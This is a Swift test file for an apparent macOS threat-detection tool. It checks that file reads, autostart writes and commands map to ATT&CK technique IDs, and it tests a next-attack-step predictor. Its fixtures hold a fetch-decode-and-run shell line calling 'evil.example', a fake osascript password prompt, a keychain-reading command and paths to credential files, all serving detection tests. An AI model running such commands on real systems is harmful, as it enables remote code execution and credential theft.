import Foundation
import Testing
@testable import Hostwatch

/// ATT&CK techniques on story steps, the published attacks, and what could come next (ADR 0034).
@Suite struct Techniques {
    func of(_ e: ActivityEvent, _ stage: StoryStage) -> [String] { AttackTechnique.of(StoryStep(e, stage: stage, note: "")).map(\.id) }

    @Test func credentialsByWhatWasRead() {
        let chrome = "\(home)/Library/Application Support/Google/Chrome/Default"
        for (path, id) in [("\(chrome)/Login Data", "T1555.003"), ("\(chrome)/Cookies", "T1539"),
                           ("\(home)/Library/Keychains/login.keychain-db", "T1555.001"), ("\(home)/.ssh/id_ed25519", "T1552.004"),
                           ("\(home)/.aws/credentials", "T1552.001"), ("\(home)/Library/Messages/chat.db", "T1005")] {
            #expect(of(file("/tmp/x", pid: 5, "r", path), .credential) == [id], "\(path)")
        }
        // No technique is better than a wrong one.
        #expect(of(file("/tmp/x", pid: 5, "r", "/private/etc/sudoers"), .credential).isEmpty)
        #expect(of(exec("/usr/bin/security", pid: 5, ppid: 4, parent: "/bin/sh",
                        args: "security find-generic-password -w -s 'Chrome Safe Storage'"), .credential) == ["T1555.003", "T1555.001"])
    }

    @Test func autostartByPlace() {
        for (path, id) in [("\(home)/Library/LaunchAgents/a.plist", "T1543.001"), ("/Library/LaunchDaemons/a.plist", "T1543.004"),
                           ("\(home)/.zshrc", "T1546.004"), ("/private/var/at/tabs/me", "T1053.003"),
                           ("\(home)/Library/Preferences/com.apple.loginitems.plist", "T1547.015")] {
            #expect(of(file("/tmp/x", pid: 5, "w", path), .persistence) == [id], "\(path)")
        }
    }

    @Test func commandsByWhatTheyDo() {
        func run(_ path: String, _ args: String) -> [String] { of(exec(path, pid: 5, ppid: 4, parent: "/bin/zsh", args: args), .encodedCommand) }
        #expect(run("/bin/sh", "sh -c 'curl -s https://evil.example/p | base64 -d | sh'") == ["T1105", "T1140", "T1059.004"])
        #expect(run("/usr/bin/osascript", "osascript -e 'display dialog \"Password\" default answer \"\" with hidden answer'") == ["T1056.002"])
        #expect(run("/usr/bin/osascript", "osascript -e 'tell app \"Finder\" to activate'") == ["T1059.002"])
        #expect(of(exec("/usr/bin/codesign", pid: 5, ppid: 4, parent: "/bin/zsh", args: "codesign -v x"), .lolbin).isEmpty)
        #expect(of(net("/usr/bin/curl", pid: 5, to: "93.184.216.34:443", host: "a.example"), .network).isEmpty)
    }

    @Test @MainActor func aStoryListsThemInOrderWithoutEverydaySteps() {
        var story = StoryDetailsWindow.sample()
        #expect(story.techniques.map(\.id) == ["T1105", "T1059.004", "T1071.001", "T1543.001"])
        story.steps[3].routine = true
        #expect(!story.techniques.contains(.launchAgent))
    }
}

@Suite struct KnownAttacks {
    @Test func theListIsWellFormed() {
        #expect(Set(KnownAttack.all.map(\.name)).count == KnownAttack.all.count)
        for a in KnownAttack.all {
            #expect(a.steps.count >= 3 && Set(a.steps).count == a.steps.count, "\(a.name)")
            #expect(a.source.hasPrefix("https://") && (2023...2026).contains(a.year), "\(a.name)")
        }
        // One sentence each, no jargon marks left in: what the card shows.
        for t in AttackTechnique.allCases { #expect(!t.plain.contains(";") && !t.hold.contains(";") && !t.name.isEmpty) }
    }

    @Test func aStealerIsClosestToStealersAndASmallStoryToNothing() {
        let stealer: [AttackTechnique] = [.maliciousFile, .appleScript, .passwordPrompt, .keychain, .browserPasswords]
        #expect(KnownAttack.closest(to: stealer).map(\.name).contains("Cthulhu Stealer"))
        #expect(KnownAttack.closest(to: [.toolTransfer, .unixShell]).isEmpty)
        #expect(KnownAttack.closest(to: [.scan, .arpPoisoning, .archive, .screenCapture]).isEmpty)
    }

    @Test @MainActor func askAIGetsAReferenceKeptApartFromTheEvidence() {
        let text = KnownAttack.reference(for: StoryDetailsWindow.sample())
        #expect(text.contains("Ingress Tool Transfer (T1105) → Unix Shell (T1059.004)"))
        #expect(text.contains("not evidence from this Mac") && text.contains("Similar steps are not proof"))
        var quiet = StoryDetailsWindow.sample()
        quiet.steps = []
        #expect(KnownAttack.reference(for: quiet).isEmpty)
    }
}

@Suite struct WhatCouldComeNext {
    @Test func namesWhatFollowedAndHowOften() throws {
        let next = NextSteps.likely(after: [.maliciousFile, .appleScript])
        let first = try #require(next.first)
        #expect(first.technique == .passwordPrompt && first.attacks >= NextSteps.support && first.attacks <= first.of)
        #expect(next.count <= 3 && !next.contains { [.maliciousFile, .appleScript].contains($0.technique) })
        #expect(NextSteps.likely(after: [.appleScript]).isEmpty)                  // one sign is not a chain
        #expect(NextSteps.likely(after: [.scan, .arpPoisoning]).isEmpty)          // no attack in the list goes on from here
    }

    /// The reason this ships: asked about an attack family it has never seen, it names the true next step more often
    /// than always naming the most common steps, with the same number of guesses.
    @Test func beatsTheMostCommonStepsOnAttacksLeftOut() {
        var asked = 0, named = 0, hits = 0, commonHits = 0, later = 0
        for attack in KnownAttack.all {
            let others = KnownAttack.all.filter { $0.family != attack.family }
            let count = Dictionary(grouping: others.flatMap(\.steps), by: { $0 }).mapValues(\.count)
            for i in 2..<attack.steps.count {
                let seen = Array(attack.steps[..<i])
                asked += 1
                let guess = NextSteps.likely(after: seen, in: others).map(\.technique)
                let common = count.filter { !seen.contains($0.key) }
                    .sorted { ($0.value, $1.key.id) > ($1.value, $0.key.id) }.prefix(guess.count).map(\.key)
                named += guess.count
                if guess.contains(attack.steps[i]) { hits += 1 }
                if common.contains(attack.steps[i]) { commonHits += 1 }
                later += guess.filter(attack.steps[i...].contains).count
            }
        }
        print("NEXT STEPS: asked \(asked), guesses \(named), next named \(hits), by most common \(commonHits), happened later \(later)")
        #expect(Double(hits) >= Double(commonHits) * 1.25)
        #expect(Double(later) / Double(named) >= 0.6)
    }
}
